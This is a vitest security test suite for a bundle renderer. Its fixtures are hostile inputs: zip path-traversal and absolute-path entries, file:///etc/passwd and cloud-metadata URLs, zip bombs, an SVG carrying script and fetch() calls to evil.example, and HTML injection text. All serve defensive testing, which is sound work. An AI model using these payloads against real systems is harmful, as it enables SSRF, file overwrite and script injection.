// CF-405: the malicious-bundle suite of renderBundle. Every malicious input is generated here (core's raw zip writer
// in packages/core/test/zip-builder.ts); a fake engine and a fake FFmpeg / FFprobe record every call, so each test can
// assert that Chrome and FFmpeg never started. Also: SVG sanitising on the server path, URLs in what the engine and
// the SVG output get, path-free error messages, and a seeded fuzz that must never escape the temp folder.
import { createHash } from 'node:crypto';
import { access, mkdir, readdir, readFile, rm, writeFile } from 'node:fs/promises';
import { basename, join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { BundleError, TemplateError, mulberry32, packBundle, type AssetRef, type CFDocument, type Node } from '@canvasforge/core';
import { RenderError, errorDetail, inputFormatForMime, renderBundle, type RenderBundleInput, type RenderOutput } from '../src/index.js';
import { buildZip, fakePng, type RawEntry } from '../../core/test/zip-builder.js';
import { fakeEngine, fakeFfmpeg, fixtureBundle, list, tempDir, TINY_PNG, type FakeEngine } from './helpers.js';

const cleanup: string[] = [];
afterEach(async () => {
	await Promise.all(cleanup.splice(0).map((dir) => rm(dir, { recursive: true, force: true })));
});
async function workDir(): Promise<string> {
	const dir = await tempDir();
	cleanup.push(dir);
	return dir;
}

const exists = (path: string): Promise<boolean> =>
	access(path).then(
		() => true,
		() => false
	);

/** The argument lists a fake FFmpeg / FFprobe logged. */
async function calls(log: string): Promise<string[][]> {
	return (await readFile(log, 'utf8')).trim().split('\n').map((line) => JSON.parse(line) as string[]);
}

async function rejection(promise: Promise<unknown>): Promise<RenderError> {
	const error = await promise.then(
		() => undefined,
		(reason: unknown) => reason
	);
	expect(error).toBeInstanceOf(RenderError);
	return error as RenderError;
}

const transform = { x: 0, y: 0, scaleX: 1, scaleY: 1, rotation: 0, skewX: 0, skewY: 0, anchorX: 0, anchorY: 0 };
const base = { visible: true, locked: false, transform, opacity: 1 } as const;

/** A small 2D document: a rectangle and an image of `asset` (default a 1 x 1 PNG). */
function doc(asset: Partial<AssetRef> = {}, extra: Partial<CFDocument> = {}, children?: Node[]): CFDocument {
	const pic: AssetRef = { id: 'pic', kind: 'image', src: 'https://example.com/pic.png', mime: 'image/png', ...asset };
	return {
		schemaVersion: '1.0',
		id: 'sec',
		title: 'Security',
		width: 64,
		height: 64,
		fps: 30,
		background: '#000000',
		fonts: [],
		assets: { pic },
		variables: {},
		audioTracks: [],
		scenes: [
			{
				id: 's1',
				name: 'One',
				durationMs: 1000,
				layers: [
					{
						id: 'l1',
						name: 'Layer',
						visible: true,
						locked: false,
						opacity: 1,
						children: children ?? [
							{ id: 'r', type: 'shape', shape: 'rect', width: 32, height: 32, fill: '#ff0000', ...base },
							{ id: 'img', type: 'image', assetId: 'pic', width: 16, height: 16, fit: 'fill', ...base }
						]
					}
				]
			}
		],
		...extra
	};
}

/** `assets/<sha256>.<ext>`, the bundle name of `bytes`. */
const hashName = (bytes: Uint8Array, ext: string): string => `assets/${createHash('sha256').update(bytes).digest('hex')}.${ext}`;
const TINY_NAME = hashName(TINY_PNG, 'png');
/** document.json of {@link doc} with its image at `src` (default the bundled PNG). */
const docJson = (src = `asset:${TINY_NAME}`, asset: Partial<AssetRef> = {}, extra: Partial<CFDocument> = {}): string => JSON.stringify(doc({ src, ...asset }, extra));
const valid = (overrides: Partial<RawEntry>[] = []): RawEntry[] =>
	[
		{ name: 'document.json', data: docJson() },
		{ name: TINY_NAME, data: TINY_PNG }
	].map((entry, index) => ({ ...entry, ...overrides[index] }));

/** Render with recording fakes; returns the error (or undefined) and what ran. */
async function attempt(bundle: Uint8Array | string, extra: Partial<RenderBundleInput> = {}, output: RenderOutput = { kind: 'video', format: 'mp4' }) {
	const dir = await workDir();
	const ff = await fakeFfmpeg();
	cleanup.push(ff.dir);
	const engine = fakeEngine();
	let error: RenderError | undefined;
	try {
		await renderBundle({ bundle, output, workDir: dir, engine, ffmpeg: ff, ...extra });
	} catch (caught) {
		expect(caught).toBeInstanceOf(RenderError);
		error = caught as RenderError;
	}
	return { error, engine, ffmpegRan: await exists(ff.log), ffprobeRan: await exists(ff.probeLog), leftovers: await list(dir) };
}

describe('every malicious bundle is refused before Chrome or FFmpeg start', () => {
	it('the harness sees a valid bundle reach the engine', async () => {
		const run = await attempt(buildZip(valid()));
		expect(run.error).toBeUndefined();
		expect(run.engine.videos).toHaveLength(1);
	});

	const zip64 = Uint8Array.of(0x01, 0x00, 0x08, 0x00, 0, 0, 0, 0, 0, 0, 0, 0);
	const html = new TextEncoder().encode('<html><script src="https://evil.example/x.js"></script></html>');
	const htmlName = hashName(html, 'png');
	const zeros = new Uint8Array(4 << 20);
	const zerosName = hashName(zeros, 'png');
	const bombPng = fakePng('', 30_000, 30_000);
	const bombName = hashName(bombPng, 'png');
	const gltf = new TextEncoder().encode(JSON.stringify({ asset: { version: '2.0' }, buffers: [{ uri: 'http://169.254.169.254/latest/meta-data', byteLength: 4 }] }));
	const gltfName = hashName(gltf, 'gltf');
	const svgBad = new TextEncoder().encode('<svg><g></svg>');
	const svgName = hashName(svgBad, 'svg');
	const extraPng = fakePng('unreferenced');
	const extraName = hashName(extraPng, 'png');
	const manyNodes = doc({ src: `asset:${TINY_NAME}` }, {}, Array.from({ length: 40 }, (_, index): Node => ({ id: `r${index}`, type: 'shape', shape: 'rect', width: 4, height: 4, fill: '#ffffff', ...base })));
	const variableUrl = doc({ src: `asset:${TINY_NAME}` }, { variables: { photo: { type: 'image', default: 'pic' } } }, [{ id: 'img', type: 'image', assetId: { var: 'photo' }, width: 16, height: 16, fit: 'fill', ...base }]);
	const variableText = doc({ src: `asset:${TINY_NAME}` }, { variables: { t: { type: 'text', default: 'x' } } }, [
		{ id: 't', type: 'text', width: 60, autoHeight: true, text: '{{t}}{{t}}{{t}}{{t}}', runs: [], paragraph: { align: 'left', lineHeight: 1.2 }, base: { fontFamily: 'sans-serif', fontSize: 10, fontWeight: 400, italic: false, fill: '#ffffff', letterSpacing: 0 }, ...base }
	]);

	const cases: { name: string; bundle: () => Uint8Array; extra?: Partial<RenderBundleInput>; code: string; bundleCode?: string; limit?: string }[] = [
		{ name: 'remote https asset', bundle: () => buildZip([{ name: 'document.json', data: docJson('https://evil.example/x.png') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'cloud metadata URL', bundle: () => buildZip([{ name: 'document.json', data: docJson('http://169.254.169.254/latest/meta-data/') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'file: URL', bundle: () => buildZip([{ name: 'document.json', data: docJson('file:///etc/passwd') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'data: URL', bundle: () => buildZip([{ name: 'document.json', data: docJson('data:image/png;base64,AAAA') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'javascript: URL', bundle: () => buildZip([{ name: 'document.json', data: docJson('javascript:alert(1)') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'encoded traversal in an asset src', bundle: () => buildZip([{ name: 'document.json', data: docJson('asset:assets/%2e%2e') }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'glTF with an external buffer', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${gltfName}`, { kind: 'model3d', mime: 'model/gltf+json' }) }, { name: gltfName, data: gltf }]), code: 'bundle_rejected', bundleCode: 'not_self_contained' },
		{ name: 'path traversal entry', bundle: () => buildZip([...valid(), { name: '../../evil.sh', data: 'x' }]), code: 'bundle_rejected', bundleCode: 'bad_path' },
		{ name: 'absolute path entry', bundle: () => buildZip([...valid(), { name: '/etc/cron.d/evil', data: 'x' }]), code: 'bundle_rejected', bundleCode: 'bad_path' },
		{ name: 'backslash entry', bundle: () => buildZip([...valid(), { name: 'assets\\..\\..\\evil', data: 'x' }]), code: 'bundle_rejected', bundleCode: 'bad_path' },
		{ name: 'symbolic link entry', bundle: () => buildZip(valid([{}, { madeBy: (3 << 8) | 20, externalAttributes: (0o120777 << 16) >>> 0 }])), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'zip64', bundle: () => buildZip(valid([{}, { extra: zip64 }])), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'encrypted entry', bundle: () => buildZip(valid([{}, { flags: 1 }])), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'local / central mismatch', bundle: () => buildZip(valid([{}, { localName: TINY_NAME.replace('assets/', 'assetz/') }])), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'overlapping entries', bundle: () => buildZip([...valid(), { name: TINY_NAME.replace(/[0-9a-f]\.png$/u, 'x.png'), data: TINY_PNG, localOffsetOf: 1 }]), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'prepended data', bundle: () => buildZip(valid(), { prepend: TINY_PNG }), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'trailing data', bundle: () => buildZip(valid(), { append: new Uint8Array(16) }), code: 'bundle_rejected', bundleCode: 'bad_zip' },
		{ name: 'zip bomb by ratio', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${zerosName}`) }, { name: zerosName, data: zeros, method: 8 }]), code: 'limit_exceeded', bundleCode: 'too_large', limit: 'maxBundleBytes' },
		{ name: 'zip bomb by total', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${zerosName}`) }, { name: zerosName, data: zeros }]), extra: { limits: { maxBundleBytes: 8 << 20, maxAssetBytes: 1 << 20 } }, code: 'limit_exceeded', bundleCode: 'too_large', limit: 'maxAssetBytes' },
		{ name: 'too many entries', bundle: () => buildZip(valid()), extra: { limits: { maxEntries: 1 } }, code: 'limit_exceeded', bundleCode: 'too_many_entries', limit: 'maxEntries' },
		{ name: 'oversize document.json', bundle: () => buildZip(valid()), extra: { limits: { maxDocumentBytes: 64 } }, code: 'limit_exceeded', bundleCode: 'too_large', limit: 'maxDocumentBytes' },
		{ name: 'image decompression bomb (30,000 px a side)', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${bombName}`) }, { name: bombName, data: bombPng }]), code: 'limit_exceeded', bundleCode: 'too_large', limit: 'maxAssetSide' },
		{ name: 'HTML as image/png', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${htmlName}`) }, { name: htmlName, data: html }]), code: 'bundle_rejected', bundleCode: 'invalid_asset' },
		{ name: 'file not named by its hash', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:assets/${'a'.repeat(64)}.png`) }, { name: `assets/${'a'.repeat(64)}.png`, data: TINY_PNG }]), code: 'bundle_rejected', bundleCode: 'hash_mismatch' },
		{ name: 'malformed SVG', bundle: () => buildZip([{ name: 'document.json', data: docJson(`asset:${svgName}`, { kind: 'svg', mime: 'image/svg+xml' }) }, { name: svgName, data: svgBad }]), code: 'bundle_rejected', bundleCode: 'invalid_asset' },
		{ name: 'unreferenced file', bundle: () => buildZip([...valid(), { name: extraName, data: extraPng }]), code: 'bundle_rejected', bundleCode: 'unexpected_entry' },
		{ name: 'too many nodes', bundle: () => buildZip([{ name: 'document.json', data: JSON.stringify(manyNodes) }, { name: TINY_NAME, data: TINY_PNG }]), extra: { limits: { maxNodes: 10 } }, code: 'limit_exceeded', bundleCode: 'too_complex', limit: 'maxNodes' },
		{ name: 'image variable naming a URL', bundle: () => buildZip([{ name: 'document.json', data: JSON.stringify(variableUrl) }, { name: TINY_NAME, data: TINY_PNG }]), extra: { variables: { photo: 'https://evil.example/x.png' } }, code: 'invalid_variables' },
		{ name: 'text variables growing the text past the limit', bundle: () => buildZip([{ name: 'document.json', data: JSON.stringify(variableText) }, { name: TINY_NAME, data: TINY_PNG }]), extra: { variables: { t: 'y'.repeat(300) }, limits: { maxTextLength: 1000 } }, code: 'limit_exceeded', bundleCode: 'too_complex', limit: 'maxTextLength' },
		{ name: 'garbage', bundle: () => new TextEncoder().encode('#EXTM3U\nhttp://evil.example/x\n'), code: 'bundle_rejected', bundleCode: 'bad_zip' }
	];

	for (const { name, bundle, extra, code, bundleCode, limit } of cases) {
		it(name, async () => {
			for (const output of [{ kind: 'video', format: 'mp4' }, { kind: 'image', format: 'png' }] as const) {
				const run = await attempt(bundle(), extra, output);
				expect(run.error?.code, `${name} (${output.kind})`).toBe(code);
				if (bundleCode) expect(run.error?.bundleCode).toBe(bundleCode);
				if (limit) expect(run.error?.limit).toBe(limit);
				expect(run.engine.videos.length + run.engine.frames.length).toBe(0);
				expect(run.ffmpegRan).toBe(false);
				expect(run.ffprobeRan).toBe(false);
				expect(run.leftovers).toEqual([]);
			}
		});
	}

	it('a bundle file over the size limit is refused before it is read', async () => {
		const dir = await workDir();
		const path = join(dir, 'big.cfz');
		await writeFile(path, new Uint8Array(2048));
		const run = await attempt(path, { limits: { maxBundleBytes: 1024 } });
		expect([run.error?.code, run.error?.limit]).toEqual(['limit_exceeded', 'maxBundleBytes']);
		expect(run.ffmpegRan || run.ffprobeRan || run.engine.videos.length > 0).toBe(false);
	});
});

describe('video assets are measured before FFmpeg decodes them', () => {
	it('declared sizes and durations over the limits are refused before FFprobe runs', async () => {
		for (const [edit, limit] of [
			[{ width: 7680, height: 4320 }, 'maxSourceVideoWidth'],
			[{ durationMs: 4 * 3600_000 }, 'maxSourceVideoDurationMs']
		] as const) {
			const { bundle } = await fixtureBundle('media', (input) => ({ ...input, assets: { ...input.assets, 'clip-video': { ...input.assets['clip-video']!, ...edit } } }));
			const run = await attempt(bundle);
			expect([run.error?.code, run.error?.limit]).toEqual(['limit_exceeded', limit]);
			expect([run.ffprobeRan, run.ffmpegRan, run.engine.videos.length]).toEqual([false, false, 0]);
		}
	});

	it('probed sizes and durations over the limits are refused after FFprobe, before FFmpeg', async () => {
		for (const [probe, limit] of [
			[{ width: 7680, height: 4320 }, 'maxSourceVideoWidth'],
			[{ durationS: 3 * 3600 }, 'maxSourceVideoDurationMs']
		] as const) {
			const dir = await workDir();
			const ff = await fakeFfmpeg({ probe });
			cleanup.push(ff.dir);
			const engine = fakeEngine();
			const { bundle } = await fixtureBundle('media');
			const error = await rejection(renderBundle({ bundle, output: { kind: 'video', format: 'webm' }, workDir: dir, engine, ffmpeg: ff }));
			expect([error.code, error.limit]).toEqual(['limit_exceeded', limit]);
			expect(await exists(ff.probeLog)).toBe(true);
			expect(await exists(ff.log)).toBe(false);
			expect(engine.videos).toHaveLength(0);
			expect(await list(dir)).toEqual([]);
		}
	});

	it('FFprobe reads only through the file protocol with the demuxer of the verified type', async () => {
		const ff = await fakeFfmpeg();
		cleanup.push(ff.dir);
		const { bundle } = await fixtureBundle('media');
		await renderBundle({ bundle, output: { kind: 'video', format: 'webm' }, workDir: await workDir(), engine: fakeEngine(), ffmpeg: ff });
		const probes = await calls(ff.probeLog);
		// The video source and its transcode, and the audio file (WebM audio) the music and voice assets share.
		expect(probes.map((args) => basename(args.at(-1)!)).sort()).toEqual(['0-source', '0.webm', 'audio-0']);
		for (const args of probes) expect(args.slice(2, 6)).toEqual(['-protocol_whitelist', 'file', '-f', 'matroska']);
	});

	it('audio assets get the demuxer of their type: MP3, WAV, Ogg, MP4 audio', async () => {
		for (const [mime, demuxer] of [
			['audio/mpeg', 'mp3'],
			['audio/wav', 'wav'],
			['audio/ogg', 'ogg'],
			['audio/mp4', 'mov']
		] as const) expect(inputFormatForMime(`${mime}; codecs=x`), mime).toBe(demuxer);
		expect(inputFormatForMime('application/x-mpegurl')).toBeUndefined();
	});

	it('a source whose probe reports no duration is transcoded with -t a second past the limit, and a longer output is refused', async () => {
		const run = async (resultS: number | null) => {
			const ff = await fakeFfmpeg({ probe: { durationS: null }, resultProbe: { durationS: resultS } });
			cleanup.push(ff.dir);
			const engine = fakeEngine();
			const { bundle } = await fixtureBundle('media', (input) => ({ ...input, assets: { ...input.assets, 'clip-video': { ...input.assets['clip-video']!, durationMs: undefined } } }));
			const error = await renderBundle({ bundle, output: { kind: 'video', format: 'webm' }, workDir: await workDir(), engine, ffmpeg: ff, limits: { maxSourceVideoDurationMs: 60_000 } }).then(
				() => undefined,
				(reason: unknown) => reason as RenderError
			);
			const transcode = (await calls(ff.log))[0]!;
			return { error, engine, cut: transcode[transcode.indexOf('-t') + 1] };
		};
		const short = await run(3);
		expect(short.error).toBeUndefined();
		expect(short.cut).toBe('61.000');
		expect(short.engine.videos).toHaveLength(1);
		const long = await run(61);
		expect([long.error?.code, long.error?.limit]).toEqual(['limit_exceeded', 'maxSourceVideoDurationMs']);
		expect(long.engine.videos).toHaveLength(0);
	});

	it('a source whose probe reports no frame size is refused before FFmpeg', async () => {
		const ff = await fakeFfmpeg({ probe: { width: null, height: null } });
		cleanup.push(ff.dir);
		const { bundle } = await fixtureBundle('media', (input) => ({ ...input, assets: { ...input.assets, 'clip-video': { ...input.assets['clip-video']!, width: undefined, height: undefined } } }));
		const error = await rejection(renderBundle({ bundle, output: { kind: 'video', format: 'webm' }, workDir: await workDir(), engine: fakeEngine(), ffmpeg: ff }));
		expect([error.code, error.limit]).toEqual(['limit_exceeded', 'maxSourceVideoWidth']);
		expect(await exists(ff.log)).toBe(false);
	});
});

describe('media that is only heard is measured and guarded like drawn video', () => {
	/** The media fixture with its video nodes turned into audio nodes on the same video asset, and a track clip on it too. */
	const heardOnly = (asset: Partial<AssetRef> = {}) => (input: CFDocument): CFDocument => {
		const toAudio = (node: Node): Node => {
			if (node.type !== 'video') return node;
			const { id, visible, locked, transform, opacity, assetId, trimInMs, volume } = node;
			return { id, type: 'audio', visible, locked, transform, opacity, assetId, trimInMs, volume: typeof volume === 'number' ? volume : 1 };
		};
		return {
			...input,
			assets: { ...input.assets, 'clip-video': { ...input.assets['clip-video']!, ...asset } },
			audioTracks: [...input.audioTracks, { id: 'video-bed', name: 'Video sound', clips: [{ assetId: 'clip-video', startMs: 0, trimInMs: 0, durationMs: 1000, volume: 1 }] }],
			scenes: input.scenes.map((scene) => ({ ...scene, layers: scene.layers.map((layer) => ({ ...layer, children: layer.children.map(toAudio) })) }))
		};
	};

	it('declared sizes and durations of a video asset used only as sound are refused before FFprobe runs', async () => {
		for (const [edit, limit] of [
			[{ width: 7680, height: 4320 }, 'maxSourceVideoWidth'],
			[{ durationMs: 10 * 3600_000 }, 'maxSourceVideoDurationMs']
		] as const) {
			const { bundle } = await fixtureBundle('media', heardOnly(edit));
			const run = await attempt(bundle);
			expect([run.error?.code, run.error?.limit]).toEqual(['limit_exceeded', limit]);
			expect([run.ffprobeRan, run.ffmpegRan, run.engine.videos.length]).toEqual([false, false, 0]);
		}
	});

	it('probed sizes and durations of a video asset used only as sound are refused before FFmpeg', async () => {
		const ff = await fakeFfmpeg({ probe: { durationS: 10 * 3600, width: 7680, height: 4320 } });
		cleanup.push(ff.dir);
		const engine = fakeEngine();
		const { bundle } = await fixtureBundle('media', heardOnly({ width: undefined, height: undefined, durationMs: undefined }));
		const error = await rejection(renderBundle({ bundle, output: { kind: 'video', format: 'mp4' }, workDir: await workDir(), engine, ffmpeg: ff }));
		expect([error.code, error.limit]).toEqual(['limit_exceeded', 'maxSourceVideoWidth']);
		expect(await exists(ff.log)).toBe(false);
		expect(engine.videos).toHaveLength(0);
	});

	it('is transcoded through the input guard, so the project never carries the raw upload', async () => {
		const ff = await fakeFfmpeg();
		cleanup.push(ff.dir);
		const engine = fakeEngine();
		const { bundle } = await fixtureBundle('media', heardOnly());
		await renderBundle({ bundle, output: { kind: 'video', format: 'mp4' }, workDir: await workDir(), engine, ffmpeg: ff });
		const [transcode] = await calls(ff.log);
		expect(transcode!.slice(transcode!.indexOf('-protocol_whitelist'), transcode!.indexOf('-i'))).toEqual(['-protocol_whitelist', 'file', '-f', 'matroska']);
		const files = engine.videos[0]!.files;
		const project = JSON.parse(new TextDecoder().decode(files.get('document.json')!)) as CFDocument;
		const clip = project.assets['clip-video']!;
		expect(clip.mime).toBe('video/webm');
		// The fake FFmpeg writes FAKE:<format>:<input bytes>; the raw upload would be an EBML file.
		const path = clip.src.slice('asset:'.length);
		expect(new TextDecoder().decode(files.get(path)!).startsWith('FAKE:webm:')).toBe(true);
	});

	it('audio assets: declared and probed durations over the limit, and a probe with no duration, are refused before Chrome', async () => {
		const declared = await attempt((await fixtureBundle('media', (input) => ({ ...input, assets: { ...input.assets, music: { ...input.assets.music!, durationMs: 3 * 3600_000 } } }))).bundle);
		expect([declared.error?.code, declared.error?.limit]).toEqual(['limit_exceeded', 'maxSourceAudioDurationMs']);
		expect([declared.ffprobeRan, declared.ffmpegRan, declared.engine.videos.length]).toEqual([false, false, 0]);
		for (const durationS of [3 * 3600, null]) {
			const ff = await fakeFfmpeg({ audioProbe: { durationS } });
			cleanup.push(ff.dir);
			const engine = fakeEngine();
			const { bundle } = await fixtureBundle('media');
			const error = await rejection(renderBundle({ bundle, output: { kind: 'video', format: 'mp4' }, workDir: await workDir(), engine, ffmpeg: ff }));
			expect([error.code, error.limit], String(durationS)).toEqual(['limit_exceeded', 'maxSourceAudioDurationMs']);
			expect(await exists(ff.log)).toBe(false);
			expect(engine.videos).toHaveLength(0);
		}
	});

	it('audio-track clips count against maxAudioClips before anything starts', async () => {
		const clip = { assetId: 'music', startMs: 0, trimInMs: 0, durationMs: 10, volume: 1 };
		const { bundle } = await fixtureBundle('media', (input) => ({ ...input, audioTracks: [{ id: 'many', name: 'Many', clips: Array.from({ length: 20 }, () => clip) }] }));
		const run = await attempt(bundle, { limits: { maxAudioClips: 10 } });
		expect([run.error?.code, run.error?.bundleCode, run.error?.limit]).toEqual(['limit_exceeded', 'too_complex', 'maxAudioClips']);
		expect([run.ffprobeRan, run.ffmpegRan, run.engine.videos.length]).toEqual([false, false, 0]);
	});
});

describe('SVG assets on the server path', () => {
	const hostile =
		'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="32" height="32" onload="fetch(\'https://evil.example/a\')">' +
		'<style>@import url(https://evil.example/s.css); rect { fill: url(https://evil.example/p.svg#x) }</style>' +
		'<script>fetch("https://evil.example/b")</script>' +
		'<foreignObject width="10" height="10"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.example/c"/></foreignObject>' +
		'<image xlink:href="https://evil.example/d.png" width="4" height="4"/><use href="https://evil.example/e.svg#x"/>' +
		'<rect width="32" height="32" fill="#00ff00" style="filter:url(https://evil.example/f.svg#x)" onclick="alert(1)"/></svg>';

	async function svgBundle(): Promise<Uint8Array> {
		const input = doc({ kind: 'svg', mime: 'image/svg+xml' }, {}, [{ id: 'logo', type: 'svg', assetId: 'pic', mode: 'texture', width: 32, height: 32, ...base }]);
		return packBundle(input, async () => new TextEncoder().encode(hostile));
	}

	it('sanitises SVG assets once, before any exporter, and reports it as a warning', async () => {
		const dir = await workDir();
		const result = await renderBundle({ bundle: await svgBundle(), output: { kind: 'svg' }, workDir: dir });
		const svg = await readFile(result.path, 'utf8');
		expect(svg).not.toMatch(/evil\.example|<script|onload|onclick|foreignObject|@import/u);
		expect(svg).toContain('#00ff00');
		expect(result.warnings.some((warning) => warning.source === 'bundle' && warning.code === 'svg_sanitized')).toBe(true);
	});

	it('hands the engine the sanitised file', async () => {
		const engine: FakeEngine = fakeEngine();
		await renderBundle({ bundle: await svgBundle(), output: { kind: 'image', format: 'png' }, workDir: await workDir(), engine });
		const files = engine.frames[0]!.files;
		const svgFiles = [...files.keys()].filter((path) => path.endsWith('.svg'));
		expect(svgFiles).toHaveLength(1);
		expect(new TextDecoder().decode(files.get(svgFiles[0]!))).not.toMatch(/evil\.example|<script|onload|foreignObject/u);
	});
});

describe('URLs in what the engine and the SVG output receive', () => {
	const hostileText = '</title><script src="https://evil.example/t.js"></script><img src=//evil.example/i>';

	function hostileDoc(): CFDocument {
		const input = doc({}, { title: hostileText.slice(0, 200), meta: { url: 'https://evil.example/meta' } });
		const scene = input.scenes[0]!;
		scene.name = hostileText.slice(0, 200);
		scene.storyboard = { cutNumber: '1', action: hostileText, dialogue: 'url(https://evil.example/x)', sound: '', telop: '' };
		scene.layers[0]!.name = '<style>@import "https://evil.example/s.css"</style>';
		return input;
	}

	it('the mode 1 project references nothing outside itself', async () => {
		const engine = fakeEngine();
		await renderBundle({ bundle: await packBundle(hostileDoc(), async () => TINY_PNG), output: { kind: 'video', format: 'mp4' }, workDir: await workDir(), engine });
		const files = engine.videos[0]!.files;
		const html = new TextDecoder().decode(files.get('index.html')!);
		// Only markup counts (hostile text is escaped into text nodes): attributes inside tags, plus the module's
		// import specifiers and new URL(...) targets.
		const tags = [...html.matchAll(/<[^>]*>/gu)].map((match) => match[0]);
		const attributes = tags.flatMap((tag) => [...tag.matchAll(/\b(?:src|href|data)\s*=\s*["']?([^"'\s>]*)/giu)].map((match) => match[1]!));
		const specifiers = [...html.matchAll(/\bfrom\s*["']([^"']*)["']|\bimport\s*\(\s*["']([^"']*)["']|new URL\(\s*["']([^"']*)["']/gu)].map((match) => match[1] ?? match[2] ?? match[3]!);
		expect(specifiers.length).toBeGreaterThan(0);
		for (const reference of [...attributes, ...specifiers]) expect(reference, reference).toMatch(/^\.\.?\//u);
		expect(tags.join('')).not.toMatch(/evil/iu);
		expect(html).not.toMatch(/url\(\s*["']?(?:https?:)?\/\//iu);
		const project = JSON.parse(new TextDecoder().decode(files.get('document.json')!)) as CFDocument;
		for (const asset of Object.values(project.assets)) expect(asset.src.startsWith('asset:assets/')).toBe(true);
	});

	it('the SVG output links only to fragments and data: URIs', async () => {
		const result = await renderBundle({ bundle: await packBundle(hostileDoc(), async () => TINY_PNG), output: { kind: 'svg' }, workDir: await workDir() });
		const svg = await readFile(result.path, 'utf8');
		// Attributes inside tags only; the hostile title and names are escaped text, which may legally contain quotes.
		const tags = [...svg.matchAll(/<[^>]*>/gu)].map((match) => match[0]);
		for (const tag of tags) for (const [, value] of tag.matchAll(/\b(?:href|xlink:href|src)\s*=\s*"([^"]*)"/gu)) expect(value!.startsWith('#') || value!.startsWith('data:'), value).toBe(true);
		expect(tags.join('')).not.toMatch(/evil/iu);
		for (const [, value] of svg.matchAll(/url\(\s*['"]?([^)'"]*)/gu)) expect(value!.startsWith('#') || value!.startsWith('data:'), value).toBe(true);
		expect(svg).not.toMatch(/<script/iu);
	});
});

describe('errors do not reveal the server', () => {
	const internals = 'Failed to launch chrome at /opt/internal/chrome-linux/chrome: libnss3.so missing; Cannot find package imported from /app/node_modules/x';

	it('engine, producer and file-system failures reach clients as a fixed message; the text stays in the cause', async () => {
		const dir = await workDir();
		const engine = fakeEngine();
		const original = engine.renderVideo.bind(engine);
		engine.renderVideo = async (job) => {
			await original(job);
			throw new Error(`${internals} (open '${join(job.projectDir, 'missing.js')}')`);
		};
		const error = await rejection(renderBundle({ bundle: buildZip(valid()), output: { kind: 'video', format: 'mp4' }, workDir: dir, engine }));
		expect(error.toJSON()).toEqual({ code: 'render_failed', message: 'the render failed' });
		expect((error.cause as Error).message).toContain('libnss3');
		expect(errorDetail(error)).toContain('/opt/internal/chrome-linux/chrome');
	});

	it('FFmpeg failures (binary, library paths, stderr) reach clients as a fixed message per step', async () => {
		const dir = await workDir();
		const ff = await fakeFfmpeg({ failWith: 1 });
		cleanup.push(ff.dir);
		const { bundle } = await fixtureBundle('media');
		const transcode = await rejection(renderBundle({ bundle, output: { kind: 'video', format: 'mp4' }, workDir: dir, engine: fakeEngine(), ffmpeg: ff }));
		expect(transcode.toJSON()).toEqual({ code: 'transcode_failed', message: 'video asset clip-video could not be transcoded' });
		expect(errorDetail(transcode)).toContain('fake ffmpeg: refusing');
		const still = await rejection(renderBundle({ bundle: buildZip(valid()), output: { kind: 'image', format: 'jpeg' }, workDir: dir, engine: fakeEngine(), ffmpeg: ff }));
		expect(still.toJSON()).toEqual({ code: 'render_failed', message: 'the still could not be converted' });
		expect(errorDetail(still)).toContain(ff.ffmpegPath);
		expect(JSON.stringify([transcode.toJSON(), still.toJSON()])).not.toMatch(/fake|refusing|\.cjs|\/tmp|\/var\//u);
	});

	it('typed messages that quote the server folders come back with placeholders', async () => {
		const dir = await workDir();
		const engine = fakeEngine();
		engine.renderVideo = async (job) => {
			throw new RenderError('missing_fonts', `no font in ${job.projectDir} (work ${dir})`);
		};
		const error = await rejection(renderBundle({ bundle: buildZip(valid()), output: { kind: 'video', format: 'mp4' }, workDir: dir, engine }));
		expect(error.code).toBe('missing_fonts');
		expect(error.message).toBe('no font in <temp>/project (work <workDir>)');
	});
});

/** The refusals a mutated bundle may cause; `render_failed` and `transcode_failed` would mean something crashed. */
const TYPED_REFUSALS = ['bundle_rejected', 'limit_exceeded', 'invalid_options', 'unknown_scene', 'missing_fonts', 'invalid_variables'];

describe('renderBundle fuzz (seeded)', () => {
	it('mutated bundles succeed or fail with a RenderError, and nothing is written outside the work folder', async () => {
		const parent = await workDir();
		const dir = join(parent, 'work');
		await mkdir(dir);
		const sentinel = join(parent, 'sentinel.txt');
		await writeFile(sentinel, 'untouched');
		const seed = buildZip(valid([{ method: 8 }, {}]));
		const random = mulberry32(0x405);
		const codes = new Map<string, number>();
		let succeeded = 0;
		for (let round = 0; round < 120; round++) {
			const mutant = seed.slice();
			const pick = (n: number): number => Math.floor(random() * n);
			for (let count = 1 + pick(4); count > 0; count--) mutant[pick(mutant.length)] = pick(256);
			const engine = fakeEngine();
			const output: RenderOutput = round % 3 === 0 ? { kind: 'svg' } : round % 3 === 1 ? { kind: 'image', format: 'png' } : { kind: 'video', format: 'webm' };
			try {
				const result = await renderBundle({ bundle: round % 10 === 0 ? mutant.subarray(0, pick(mutant.length)) : mutant, output, workDir: dir, engine });
				succeeded += 1;
				expect(result.path.startsWith(dir)).toBe(true);
				await rm(result.path);
			} catch (error) {
				if (!(error instanceof RenderError)) throw new Error(`round ${round}: ${String(error)}`, { cause: error });
				// A crash anywhere (unpacker, exporter, engine) becomes render_failed with a native error as its cause:
